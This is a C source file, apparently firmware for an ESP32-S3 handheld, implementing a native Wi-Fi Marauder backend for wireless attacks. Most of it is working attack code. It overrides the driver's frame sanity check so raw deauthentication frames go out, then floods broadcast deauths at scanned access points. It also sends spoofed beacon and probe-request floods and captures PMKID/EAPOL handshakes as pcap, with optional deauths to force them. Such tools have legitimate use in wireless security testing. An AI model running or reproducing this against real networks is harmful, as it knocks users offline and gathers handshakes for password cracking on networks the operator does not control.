/**
 * @file wifi_marauder_native.c
 * Native Wi-Fi Marauder backend on the ESP32-S3 radio
 *
 * Speaks the text protocol of the esp32_marauder firmware on top of `esp_wifi`, so the
 * unchanged Wi-Fi Marauder app drives the board's own radio instead of a second ESP32 over a
 * UART. See docs/decisions.md 28 for scope and the Bluetooth exclusion.
 *
 * Implemented: AP scan, list/select, SSID list, deauthentication, beacon spam (list, random
 * and the built-in Rickroll set), probe-request flood, raw and PMKID packet capture with a
 * pcap stream, channel set and stop. BLE spam, airtag, GPS wardriving and the evil portal are
 * out of this pass and answered with a notice.
 *
 * Raw transmission uses esp_wifi_80211_tx in promiscuous mode. Deauthentication frames are
 * rejected by the stock driver's frame check, so ieee80211_raw_frame_sanity_check is
 * overridden below, the same way esp32_marauder does it.
 */
#include "wifi_marauder_native.h"

#include <furi.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <esp_wifi.h>
#include <esp_wifi_types.h>
#include <esp_event.h>
#include <esp_netif.h>
#include <esp_random.h>
#include <esp_timer.h>
#include <nvs_flash.h>

#include "ble_nimble.h"

#define TAG "WifiMarauder"

#define MAX_APS       48
#define MAX_STATIONS  48
#define MAX_SSIDS     32
#define SSID_MAX_LEN  32
#define CMD_LINE_MAX  256
#define CMD_QUEUE_LEN 8

/* Toggle markers the app watches for to route the pcap byte stream to a file. */
#define PCAP_BEGIN       "[BUF/BEGIN]"
#define PCAP_CLOSE       "[BUF/CLOSE]"
#define PCAP_LINKTYPE    105 /* LINKTYPE_IEEE802_11 */
#define DEAUTH_PER_TICK  4
#define TX_TICK_DELAY_MS 30
#define HOP_PERIOD_MS    250

typedef enum {
    OpNone,
    OpDeauth,
    OpBeacon,
    OpProbe,
    OpSniffRaw,
    OpSniffPmkid,
} MarauderOp;

typedef struct {
    bool running;
    WifiMarauderNativeOutput out_cb;
    void* out_ctx;

    FuriThread* worker;
    FuriMessageQueue* cmd_queue;
    volatile bool stop_worker;

    FuriMutex* line_mutex;
    char line[CMD_LINE_MAX];
    size_t line_len;

    esp_netif_t* netif;

    wifi_ap_record_t aps[MAX_APS];
    uint16_t ap_count;
    bool ap_selected[MAX_APS];

    uint8_t stations[MAX_STATIONS][6];
    uint16_t station_count;
    bool station_selected[MAX_STATIONS];

    char ssids[MAX_SSIDS][SSID_MAX_LEN + 1];
    uint16_t ssid_count;

    MarauderOp op;
    const char* const* beacon_list; /* for Rickroll and other built-in sets */
    uint16_t beacon_list_count;
    bool pmkid_deauth;
    int fixed_channel; /* 0 = hop across the band */
    uint8_t hop_channel;
    uint32_t last_hop_tick;

    bool promiscuous;
    bool pcap_open;
} MarauderState;

static MarauderState m;

static const char* const rickroll_ssids[] = {
    "01 Never gonna give you up",
    "02 Never gonna let you down",
    "03 Never gonna run around",
    "04 and desert you",
    "05 Never gonna make you cry",
    "06 Never gonna say goodbye",
    "07 Never gonna tell a lie",
    "08 and hurt you",
};

/* ieee80211_raw_frame_sanity_check lives in libnet80211.a and rejects deauth frames passed to
 * esp_wifi_80211_tx. Defining it here overrides the library copy so raw deauth goes out. */
int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    UNUSED(arg);
    UNUSED(arg2);
    UNUSED(arg3);
    return 0;
}

/* ---- output helpers ---- */

static void out_raw(const void* data, size_t len) {
    if(m.out_cb && len) m.out_cb((const uint8_t*)data, len, m.out_ctx);
}

static void out_str(const char* s) {
    out_raw(s, strlen(s));
}

static void out_fmt(const char* fmt, ...) {
    char buf[160];
    va_list args;
    va_start(args, fmt);
    int n = vsnprintf(buf, sizeof(buf), fmt, args);
    va_end(args);
    if(n > 0) out_raw(buf, (size_t)MIN((size_t)n, sizeof(buf) - 1));
}

/* ---- pcap stream ---- */

static void pcap_begin(void) {
    if(m.pcap_open) return;
    out_str(PCAP_BEGIN);
    /* Global header, little-endian, as libpcap writes it. */
    uint8_t hdr[24];
    uint32_t magic = 0xa1b2c3d4;
    memcpy(hdr + 0, &magic, 4);
    hdr[4] = 2;
    hdr[5] = 0;
    hdr[6] = 4;
    hdr[7] = 0; /* version 2.4 */
    memset(hdr + 8, 0, 8); /* thiszone + sigfigs */
    uint32_t snaplen = 65535;
    memcpy(hdr + 16, &snaplen, 4);
    uint32_t linktype = PCAP_LINKTYPE;
    memcpy(hdr + 20, &linktype, 4);
    out_raw(hdr, sizeof(hdr));
    m.pcap_open = true;
}

static void pcap_close(void) {
    if(!m.pcap_open) return;
    m.pcap_open = false;
    out_str(PCAP_CLOSE);
}

static void pcap_record(const uint8_t* frame, uint32_t len) {
    if(!m.pcap_open || !len) return;
    int64_t now = esp_timer_get_time();
    uint32_t ts_sec = (uint32_t)(now / 1000000);
    uint32_t ts_usec = (uint32_t)(now % 1000000);
    uint8_t rec[16];
    memcpy(rec + 0, &ts_sec, 4);
    memcpy(rec + 4, &ts_usec, 4);
    memcpy(rec + 8, &len, 4);
    memcpy(rec + 12, &len, 4);
    out_raw(rec, sizeof(rec));
    out_raw(frame, len);
}

/* ---- esp_wifi lifecycle ---- */

static bool wifi_hw_start(void) {
    esp_err_t err = nvs_flash_init();
    if(err == ESP_ERR_NVS_NO_FREE_PAGES || err == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        nvs_flash_erase();
        err = nvs_flash_init();
    }

    if(esp_netif_init() != ESP_OK) return false;
    esp_err_t loop = esp_event_loop_create_default();
    if(loop != ESP_OK && loop != ESP_ERR_INVALID_STATE) return false;

    m.netif = esp_netif_create_default_wifi_sta();

    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    if(esp_wifi_init(&cfg) != ESP_OK) goto fail_netif;
    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    if(esp_wifi_set_mode(WIFI_MODE_STA) != ESP_OK) goto fail_wifi;
    if(esp_wifi_start() != ESP_OK) goto fail_wifi;
    esp_wifi_set_ps(WIFI_PS_NONE);
    return true;

fail_wifi:
    esp_wifi_deinit();
fail_netif:
    if(m.netif) {
        esp_netif_destroy_default_wifi(m.netif);
        m.netif = NULL;
    }
    return false;
}

static void wifi_hw_stop(void) {
    if(m.promiscuous) {
        esp_wifi_set_promiscuous(false);
        m.promiscuous = false;
    }
    esp_wifi_stop();
    esp_wifi_deinit();
    if(m.netif) {
        esp_netif_destroy_default_wifi(m.netif);
        m.netif = NULL;
    }
}

/* ---- frame builders ---- */

static void random_mac(uint8_t mac[6]) {
    esp_fill_random(mac, 6);
    mac[0] = (mac[0] & 0xFE) | 0x02; /* unicast, locally administered */
}

static void set_channel(uint8_t channel) {
    if(channel >= 1 && channel <= 14) {
        esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    }
}

static void send_deauth(const uint8_t bssid[6], uint8_t channel) {
    set_channel(channel);
    uint8_t frame[26] = {
        0xC0, 0x00, 0x00, 0x00, /* deauth, no duration */
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, /* addr1: broadcast */
        0, 0, 0, 0, 0, 0, /* addr2: AP */
        0, 0, 0, 0, 0, 0, /* addr3: AP */
        0x00, 0x00, /* seq */
        0x07, 0x00, /* reason: class 3 frame from nonassociated STA */
    };
    memcpy(frame + 10, bssid, 6);
    memcpy(frame + 16, bssid, 6);
    for(int i = 0; i < DEAUTH_PER_TICK; i++) {
        esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
    }
}

static void send_beacon(const char* ssid, uint8_t channel) {
    set_channel(channel);
    size_t ssid_len = strlen(ssid);
    if(ssid_len > SSID_MAX_LEN) ssid_len = SSID_MAX_LEN;

    uint8_t frame[128];
    size_t n = 0;
    uint8_t src[6];
    random_mac(src);

    frame[n++] = 0x80; /* beacon */
    frame[n++] = 0x00;
    frame[n++] = 0x00; /* duration */
    frame[n++] = 0x00;
    memset(frame + n, 0xFF, 6); /* addr1: broadcast */
    n += 6;
    memcpy(frame + n, src, 6); /* addr2 */
    n += 6;
    memcpy(frame + n, src, 6); /* addr3 (bssid) */
    n += 6;
    frame[n++] = 0x00; /* seq */
    frame[n++] = 0x00;
    memset(frame + n, 0x00, 8); /* timestamp */
    n += 8;
    frame[n++] = 0x64; /* beacon interval 100 TU */
    frame[n++] = 0x00;
    frame[n++] = 0x01; /* capability: ESS */
    frame[n++] = 0x04;
    frame[n++] = 0x00; /* SSID element */
    frame[n++] = (uint8_t)ssid_len;
    memcpy(frame + n, ssid, ssid_len);
    n += ssid_len;
    frame[n++] = 0x01; /* supported rates */
    frame[n++] = 0x08;
    static const uint8_t rates[8] = {0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c};
    memcpy(frame + n, rates, sizeof(rates));
    n += sizeof(rates);
    frame[n++] = 0x03; /* DS parameter set */
    frame[n++] = 0x01;
    frame[n++] = channel;

    esp_wifi_80211_tx(WIFI_IF_STA, frame, n, false);
}

static void send_probe(const char* ssid, uint8_t channel) {
    set_channel(channel);
    size_t ssid_len = ssid ? strlen(ssid) : 0;
    if(ssid_len > SSID_MAX_LEN) ssid_len = SSID_MAX_LEN;

    uint8_t frame[96];
    size_t n = 0;
    uint8_t src[6];
    random_mac(src);

    frame[n++] = 0x40; /* probe request */
    frame[n++] = 0x00;
    frame[n++] = 0x00;
    frame[n++] = 0x00;
    memset(frame + n, 0xFF, 6); /* addr1 broadcast */
    n += 6;
    memcpy(frame + n, src, 6); /* addr2 */
    n += 6;
    memset(frame + n, 0xFF, 6); /* addr3 broadcast */
    n += 6;
    frame[n++] = 0x00;
    frame[n++] = 0x00;
    frame[n++] = 0x00; /* SSID element */
    frame[n++] = (uint8_t)ssid_len;
    if(ssid_len) {
        memcpy(frame + n, ssid, ssid_len);
        n += ssid_len;
    }
    frame[n++] = 0x01; /* supported rates */
    frame[n++] = 0x08;
    static const uint8_t rates[8] = {0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c};
    memcpy(frame + n, rates, sizeof(rates));
    n += sizeof(rates);

    esp_wifi_80211_tx(WIFI_IF_STA, frame, n, false);
}

/* ---- packet capture ---- */

static bool frame_is_eapol(const uint8_t* f, uint32_t len) {
    /* LLC/SNAP header carrying EtherType 0x888E (EAPOL), after the 802.11 data header. */
    static const uint8_t snap_eapol[8] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E};
    if(len < 32) return false;
    for(uint32_t i = 24; i + sizeof(snap_eapol) <= len && i < 40; i++) {
        if(!memcmp(f + i, snap_eapol, sizeof(snap_eapol))) return true;
    }
    return false;
}

static bool mac_is_known_ap(const uint8_t* mac) {
    for(uint16_t i = 0; i < m.ap_count; i++) {
        if(!memcmp(m.aps[i].bssid, mac, 6)) return true;
    }
    return false;
}

static void station_record(const uint8_t* mac) {
    if(mac[0] & 0x01) return; /* broadcast or multicast */
    if(mac_is_known_ap(mac)) return;
    for(uint16_t i = 0; i < m.station_count; i++) {
        if(!memcmp(m.stations[i], mac, 6)) return;
    }
    if(m.station_count < MAX_STATIONS) {
        memcpy(m.stations[m.station_count++], mac, 6);
    }
}

static void promiscuous_cb(void* buf, wifi_promiscuous_pkt_type_t type) {
    UNUSED(type);
    if(!m.running || !m.pcap_open) return;
    const wifi_promiscuous_pkt_t* pkt = buf;
    uint32_t len = pkt->rx_ctrl.sig_len;
    if(len < 24 || len > 2000) return;

    /* While sniffing raw, note the transmitter of data frames as a candidate station. */
    uint8_t frame_type = (pkt->payload[0] >> 2) & 0x03;
    if(m.op == OpSniffRaw && frame_type == 2) station_record(pkt->payload + 10);

    if(m.op == OpSniffPmkid && !frame_is_eapol(pkt->payload, len)) return;
    pcap_record(pkt->payload, len);
}

static void sniff_start(MarauderOp op, bool pmkid_deauth) {
    m.op = op;
    m.pmkid_deauth = pmkid_deauth;
    wifi_promiscuous_filter_t filter = {.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL};
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(promiscuous_cb);
    esp_wifi_set_promiscuous(true);
    m.promiscuous = true;
    if(m.fixed_channel) set_channel((uint8_t)m.fixed_channel);
    m.hop_channel = m.fixed_channel ? (uint8_t)m.fixed_channel : 1;
    pcap_begin();
}

/* ---- operation control ---- */

static void op_stop(bool announce) {
    bool was_busy = (m.op != OpNone);
    if(m.pcap_open) pcap_close();
    if(m.promiscuous) {
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(NULL);
        m.promiscuous = false;
    }
    m.op = OpNone;
    m.beacon_list = NULL;
    m.beacon_list_count = 0;
    if(announce && was_busy) out_str("Stopped\n");
}

static void tx_tick(void) {
    switch(m.op) {
    case OpDeauth: {
        bool any = false;
        for(uint16_t i = 0; i < m.ap_count; i++) {
            if(m.ap_selected[i]) {
                send_deauth(m.aps[i].bssid, m.aps[i].primary);
                any = true;
            }
        }
        if(!any) {
            for(uint16_t i = 0; i < m.ap_count; i++) {
                send_deauth(m.aps[i].bssid, m.aps[i].primary);
            }
        }
        break;
    }
    case OpBeacon: {
        uint8_t channels[3] = {1, 6, 11};
        if(m.beacon_list) {
            for(uint16_t i = 0; i < m.beacon_list_count; i++) {
                send_beacon(m.beacon_list[i], channels[i % 3]);
            }
        } else {
            for(uint16_t i = 0; i < m.ssid_count; i++) {
                send_beacon(m.ssids[i], channels[i % 3]);
            }
        }
        break;
    }
    case OpProbe: {
        bool any = false;
        for(uint16_t i = 0; i < m.ap_count; i++) {
            if(m.ap_selected[i]) {
                send_probe((const char*)m.aps[i].ssid, m.aps[i].primary);
                any = true;
            }
        }
        if(!any) send_probe(NULL, m.hop_channel ? m.hop_channel : 1);
        break;
    }
    default:
        break;
    }
}

static void sniff_tick(void) {
    if(m.fixed_channel) return;
    uint32_t now = furi_get_tick();
    if(now - m.last_hop_tick < furi_ms_to_ticks(HOP_PERIOD_MS)) return;
    m.last_hop_tick = now;
    m.hop_channel = (m.hop_channel % 13) + 1;
    set_channel(m.hop_channel);
    if(m.op == OpSniffPmkid && m.pmkid_deauth) {
        for(uint16_t i = 0; i < m.ap_count; i++) {
            if(m.aps[i].primary == m.hop_channel) send_deauth(m.aps[i].bssid, m.hop_channel);
        }
    }
}

/* ---- commands ---- */

static void do_scan_ap(void) {
    op_stop(false);
    esp_wifi_set_promiscuous(false);
    m.promiscuous = false;
    out_str("Scanning for APs...\n");

    wifi_scan_config_t sc = {.show_hidden = true};
    if(esp_wifi_scan_start(&sc, true) != ESP_OK) {
        out_str("Scan failed\n");
        return;
    }
    uint16_t found = 0;
    esp_wifi_scan_get_ap_num(&found);
    uint16_t want = MIN(found, (uint16_t)MAX_APS);
    esp_wifi_scan_get_ap_records(&want, m.aps);
    m.ap_count = want;
    memset(m.ap_selected, 0, sizeof(m.ap_selected));

    out_fmt("Found %u APs:\n", m.ap_count);
    for(uint16_t i = 0; i < m.ap_count; i++) {
        const uint8_t* b = m.aps[i].bssid;
        out_fmt(
            "%u | %s | Ch:%d | RSSI:%d | %02X:%02X:%02X:%02X:%02X:%02X\n",
            i,
            m.aps[i].ssid[0] ? (const char*)m.aps[i].ssid : "(hidden)",
            m.aps[i].primary,
            m.aps[i].rssi,
            b[0],
            b[1],
            b[2],
            b[3],
            b[4],
            b[5]);
    }
    out_str("Scan done\n");
}

static void do_list_aps(void) {
    if(m.ap_count == 0) {
        out_str("No APs. Run Scan first.\n");
        return;
    }
    for(uint16_t i = 0; i < m.ap_count; i++) {
        out_fmt(
            "%u |%s %s | Ch:%d\n",
            i,
            m.ap_selected[i] ? "*" : " ",
            m.aps[i].ssid[0] ? (const char*)m.aps[i].ssid : "(hidden)",
            m.aps[i].primary);
    }
}

static void do_list_ssids(void) {
    if(m.ssid_count == 0) {
        out_str("SSID list empty.\n");
        return;
    }
    for(uint16_t i = 0; i < m.ssid_count; i++) {
        out_fmt("%u | %s\n", i, m.ssids[i]);
    }
}

static void do_list_stations(void) {
    if(m.station_count == 0) {
        out_str("No stations. Run a raw sniff to discover them.\n");
        return;
    }
    for(uint16_t i = 0; i < m.station_count; i++) {
        const uint8_t* s = m.stations[i];
        out_fmt(
            "%u |%s %02X:%02X:%02X:%02X:%02X:%02X\n",
            i,
            m.station_selected[i] ? "*" : " ",
            s[0],
            s[1],
            s[2],
            s[3],
            s[4],
            s[5]);
    }
}

static void do_select_stations(const char* args) {
    if(!args) return;
    if(strstr(args, "all")) {
        for(uint16_t i = 0; i < m.station_count; i++) m.station_selected[i] = true;
        out_str("Selected all stations\n");
        return;
    }
    const char* p = args;
    while(*p) {
        while(*p == ' ' || *p == ',') p++;
        if(*p < '0' || *p > '9') {
            if(*p) p++;
            continue;
        }
        unsigned idx = (unsigned)strtoul(p, (char**)&p, 10);
        if(idx < m.station_count) m.station_selected[idx] = true;
    }
    out_str("Selection updated\n");
}

static void do_select_aps(const char* args) {
    if(!args) return;
    if(strstr(args, "all")) {
        for(uint16_t i = 0; i < m.ap_count; i++) m.ap_selected[i] = true;
        out_str("Selected all APs\n");
        return;
    }
    const char* p = args;
    while(*p) {
        while(*p == ' ' || *p == ',') p++;
        if(*p < '0' || *p > '9') {
            if(*p) p++;
            continue;
        }
        unsigned idx = (unsigned)strtoul(p, (char**)&p, 10);
        if(idx < m.ap_count) m.ap_selected[idx] = true;
    }
    out_str("Selection updated\n");
}

static void ssid_add(const char* name) {
    if(m.ssid_count >= MAX_SSIDS) return;
    strncpy(m.ssids[m.ssid_count], name, SSID_MAX_LEN);
    m.ssids[m.ssid_count][SSID_MAX_LEN] = '\0';
    m.ssid_count++;
}

static void ssid_add_random(int count) {
    static const char charset[] = "ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnpqrstuvwxyz0123456789";
    for(int c = 0; c < count && m.ssid_count < MAX_SSIDS; c++) {
        char name[11];
        for(int i = 0; i < 10; i++) {
            name[i] = charset[esp_random() % (sizeof(charset) - 1)];
        }
        name[10] = '\0';
        ssid_add(name);
    }
}

static void do_attack(const char* args) {
    if(!args) {
        out_str("attack needs -t <type>\n");
        return;
    }
    const char* t = strstr(args, "-t ");
    const char* type = t ? t + 3 : args;
    op_stop(false);

    if(!strncmp(type, "deauth", 6)) {
        if(m.ap_count == 0) {
            out_str("No APs. Run Scan first.\n");
            return;
        }
        m.op = OpDeauth;
        esp_wifi_set_promiscuous(true);
        m.promiscuous = true;
        out_str("Deauthenticating... (BACK to stop)\n");
    } else if(!strncmp(type, "rickroll", 8)) {
        m.op = OpBeacon;
        m.beacon_list = rickroll_ssids;
        m.beacon_list_count = COUNT_OF(rickroll_ssids);
        esp_wifi_set_promiscuous(true);
        m.promiscuous = true;
        out_str("Rickroll beacon spam... (BACK to stop)\n");
    } else if(!strncmp(type, "beacon", 6)) {
        if(m.ssid_count == 0 && !strstr(args, "-r")) {
            out_str("SSID list empty. Add SSIDs first.\n");
            return;
        }
        if(strstr(args, "-r") && m.ssid_count == 0) ssid_add_random(10);
        m.op = OpBeacon;
        esp_wifi_set_promiscuous(true);
        m.promiscuous = true;
        out_str("Beacon spam... (BACK to stop)\n");
    } else if(!strncmp(type, "probe", 5)) {
        if(m.ap_count == 0) {
            out_str("No APs. Run Scan first.\n");
            return;
        }
        m.op = OpProbe;
        esp_wifi_set_promiscuous(true);
        m.promiscuous = true;
        out_str("Probe flood... (BACK to stop)\n");
    } else {
        out_fmt("Attack '%s' not supported on this build\n", type);
    }
}

static int parse_channel_flag(const char* args) {
    const char* c = args ? strstr(args, "-c ") : NULL;
    if(!c) return 0;
    int ch = atoi(c + 3);
    if(ch < 1 || ch > 14) return 0;
    return ch;
}

static void handle_command(const char* cmd) {
    while(*cmd == ' ') cmd++;
    if(!*cmd) return;

    const char* args = strchr(cmd, ' ');
    if(args) args++;

    if(!strncmp(cmd, "stopscan", 8) || !strncmp(cmd, "stop", 4)) {
        op_stop(true);
    } else if(!strncmp(cmd, "scanap", 6) || !strncmp(cmd, "scanall", 7) || !strcmp(cmd, "scan")) {
        do_scan_ap();
    } else if(!strncmp(cmd, "list", 4)) {
        if(args && strstr(args, "-s"))
            do_list_ssids();
        else if(args && strstr(args, "-c"))
            do_list_stations();
        else
            do_list_aps();
    } else if(!strncmp(cmd, "select", 6)) {
        if(args && strstr(args, "-c"))
            do_select_stations(args);
        else
            do_select_aps(args);
    } else if(!strncmp(cmd, "ssid", 4)) {
        if(args && strstr(args, "-r")) {
            m.ssid_count = 0;
            out_str("SSID list cleared\n");
        } else if(args && strstr(args, "-g")) {
            const char* g = strstr(args, "-g");
            int count = atoi(g + 2);
            if(count <= 0) count = 1;
            ssid_add_random(count);
            out_fmt("Added random SSIDs (%u total)\n", m.ssid_count);
        } else if(args && strstr(args, "-n")) {
            const char* n = strstr(args, "-n");
            n += 2;
            while(*n == ' ') n++;
            if(*n) {
                ssid_add(n);
                out_fmt("Added SSID '%s'\n", n);
            }
        }
    } else if(!strncmp(cmd, "clearlist", 9)) {
        if(args && strstr(args, "-s")) {
            m.ssid_count = 0;
            out_str("SSID list cleared\n");
        } else if(args && strstr(args, "-c")) {
            m.station_count = 0;
            memset(m.station_selected, 0, sizeof(m.station_selected));
            out_str("Station list cleared\n");
        } else {
            m.ap_count = 0;
            memset(m.ap_selected, 0, sizeof(m.ap_selected));
            out_str("AP list cleared\n");
        }
    } else if(!strncmp(cmd, "channel", 7)) {
        if(args && strstr(args, "-s")) {
            const char* s = strstr(args, "-s");
            int ch = atoi(s + 2);
            if(ch >= 1 && ch <= 14) {
                m.fixed_channel = ch;
                set_channel((uint8_t)ch);
                out_fmt("Channel set to %d\n", ch);
            }
        } else {
            uint8_t ch = 0;
            wifi_second_chan_t sec;
            esp_wifi_get_channel(&ch, &sec);
            out_fmt("Channel: %d\n", ch);
        }
    } else if(!strncmp(cmd, "attack", 6)) {
        do_attack(args);
    } else if(!strncmp(cmd, "sniffraw", 8)) {
        op_stop(false);
        m.fixed_channel = parse_channel_flag(args);
        out_str("Sniffing raw packets... (BACK to stop)\n");
        sniff_start(OpSniffRaw, false);
    } else if(!strncmp(cmd, "sniffpmkid", 10)) {
        op_stop(false);
        m.fixed_channel = parse_channel_flag(args);
        bool dauth = args && strstr(args, "-d");
        out_str("Sniffing for PMKID/EAPOL... (BACK to stop)\n");
        sniff_start(OpSniffPmkid, dauth);
    } else if(!strncmp(cmd, "reboot", 6)) {
        out_str("Rebooting...\n");
        furi_delay_ms(100);
        esp_restart();
    } else if(!strncmp(cmd, "update", 6) || !strncmp(cmd, "version", 7)) {
        out_str("Momentum T-Embed native Marauder backend\n");
    } else if(!strncmp(cmd, "blespam", 7) || !strncmp(cmd, "btwardrive", 10)) {
        out_str("BLE features are not available on this build\n");
    } else {
        out_fmt("Unknown command: %s\n", cmd);
    }
}

/* ---- worker ---- */

static int32_t worker_thread(void* context) {
    UNUSED(context);
    char line[CMD_LINE_MAX];

    while(!m.stop_worker) {
        bool tx_active = (m.op == OpDeauth || m.op == OpBeacon || m.op == OpProbe);
        bool sniff_active = (m.op == OpSniffRaw || m.op == OpSniffPmkid);
        uint32_t wait = tx_active ? 0 : (sniff_active ? furi_ms_to_ticks(HOP_PERIOD_MS) :
                                                        FuriWaitForever);

        if(furi_message_queue_get(m.cmd_queue, line, wait) == FuriStatusOk) {
            handle_command(line);
        }
        if(m.stop_worker) break;

        if(m.op == OpDeauth || m.op == OpBeacon || m.op == OpProbe) {
            tx_tick();
            furi_delay_ms(TX_TICK_DELAY_MS);
        } else if(m.op == OpSniffRaw || m.op == OpSniffPmkid) {
            sniff_tick();
        }
    }

    op_stop(false);
    return 0;
}

/* ---- public API ---- */

bool wifi_marauder_native_start(WifiMarauderNativeOutput out_cb, void* out_context) {
    furi_check(out_cb);
    if(m.running) return false;
    if(ble_nimble_is_running()) {
        FURI_LOG_W(TAG, "BLE radio is active, refusing to start Wi-Fi");
        return false;
    }

    memset(&m, 0, sizeof(m));
    m.out_cb = out_cb;
    m.out_ctx = out_context;
    m.op = OpNone;

    if(!wifi_hw_start()) {
        FURI_LOG_E(TAG, "esp_wifi failed to start");
        m.out_cb = NULL;
        return false;
    }

    m.line_mutex = furi_mutex_alloc(FuriMutexTypeNormal);
    m.cmd_queue = furi_message_queue_alloc(CMD_QUEUE_LEN, CMD_LINE_MAX);
    m.stop_worker = false;
    m.worker = furi_thread_alloc_ex("WifiMarauderNative", 4096, worker_thread, NULL);
    m.running = true;
    furi_thread_start(m.worker);

    FURI_LOG_I(TAG, "Native Marauder backend started");
    return true;
}

void wifi_marauder_native_stop(void) {
    if(!m.running) return;

    m.stop_worker = true;
    /* Unblock the worker if it is waiting on the queue. */
    char empty[CMD_LINE_MAX] = {0};
    furi_message_queue_put(m.cmd_queue, empty, 0);
    furi_thread_join(m.worker);
    furi_thread_free(m.worker);
    m.worker = NULL;

    op_stop(false);
    wifi_hw_stop();

    furi_message_queue_free(m.cmd_queue);
    m.cmd_queue = NULL;
    furi_mutex_free(m.line_mutex);
    m.line_mutex = NULL;

    m.running = false;
    m.out_cb = NULL;
    m.out_ctx = NULL;
    FURI_LOG_I(TAG, "Native Marauder backend stopped");
}

void wifi_marauder_native_feed(const uint8_t* data, size_t len) {
    if(!m.running || !m.line_mutex) return;
    furi_mutex_acquire(m.line_mutex, FuriWaitForever);
    for(size_t i = 0; i < len; i++) {
        char c = (char)data[i];
        if(c == '\n' || c == '\r') {
            if(m.line_len > 0) {
                m.line[m.line_len] = '\0';
                furi_message_queue_put(m.cmd_queue, m.line, 0);
                m.line_len = 0;
            }
        } else if(m.line_len < CMD_LINE_MAX - 1) {
            m.line[m.line_len++] = c;
        }
    }
    furi_mutex_release(m.line_mutex);
}

bool wifi_marauder_native_is_running(void) {
    return m.running;
}
